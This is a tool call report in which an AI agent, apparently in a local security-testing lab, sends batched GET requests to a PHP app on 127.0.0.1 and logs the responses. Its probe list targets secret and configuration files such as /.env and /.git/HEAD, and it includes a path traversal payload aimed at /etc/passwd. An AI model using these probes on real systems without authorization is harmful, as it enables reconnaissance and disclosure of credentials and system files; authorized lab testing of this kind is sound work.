# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4
- **Identifier**: probe_hidden_endpoints
- **Call ID**: 3JWqK6jz3XsGEEh76CBkzfxpmem

## Parameters

Parameter generation took **2.24s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "batch_do_http_request",
  "identifier": "probe_hidden_endpoints",
  "params": {
    "base-url": "http://127.0.0.1:8080",
    "method": "GET",
    "concurrent": 5,
    "timeout": 10,
    "redirect-times": 0,
    "exclude-code": "404",
    "max-body-size": 8192
  }
}
```

<|TOOL_PARAM_paths_2m2iF|>
/.git/HEAD
/.env
/config.php
/db.php
/phpinfo.php
/info.php
/login.php.bak
/search.php.bak
/index.php.bak
/web.config
/admin.php
/admin/
/register.php
/forgot.php
/password.php
/reset.php
/.
/..
/search.php?file=../../etc/passwd
<|TOOL_PARAM_paths_END_2m2iF|>
``````````

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:8080
concurrent: 5
delay-seconds: 0
exclude-code: "404"
https: auto
max-body-size: 8192
method: GET
paths: |-
    /.git/HEAD
    /.env
    /config.php
    /db.php
    /phpinfo.php
    /info.php
    /login.php.bak
    /search.php.bak
    /index.php.bak
    /web.config
    /admin.php
    /admin/
    /register.php
    /forgot.php
    /password.php
    /reset.php
    /.
    /..
    /search.php?file=../../etc/passwd
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 19
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [17/19] /. -> Status: 200, Size: 229 bytes
[info] [18/19] /.. -> Status: 400, Size: 303 bytes
[info] [19/19] /search.php?file=../../etc/passwd -> Status: 200, Size: 372 bytes
[info] === Batch Request Summary ===
[info] Total: 19, Success: 3, Filtered: 16, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1336431064.txt
[info] === Batch HTTP Request Results ===
Total Requests: 19
Successful: 3
Filtered: 16
Errors: 0

--- Request #17 ---
Path: /.
Status: 200
Size: 229 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 03:05:13 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Set-Cookie: PHPSESSID=46608b3630a70ead9dd7bb1a52f1adab; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 229

 

    <html>
    <head><title>PHPAbUsers</title></head>
    <body>
        <p><h3>Available functions</h3></p>
        <a href="/search.php">Search users</a><br>
        <a href="/login.php">Login</a><br>
    </body>
    </html>

--- Request #18 ---
Path: /..
Status: 400
Size: 303 bytes
HTTPS: false
Response:
HTTP/1.1 400 Bad Request
Date: Fri, 04 Dec 2026 03:05:13 GMT
Server: Apache/2.4.54 (Debian)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 303

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>400 Bad Request</title>
</head><body>
<h1>Bad Request</h1>
<p>Your browser sent a request that this server could not understand.<br />
</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 8080</address>
</body></html>


--- Request #19 ---
Path: /search.php?file=../../etc/passwd
Status: 200
Size: 372 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 03:05:13 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>


[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 17     /.                                                 200      229       
[info] 18     /..                                                400      303       
[info] 19     /search.php?file=../../etc/passwd                  200      372       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
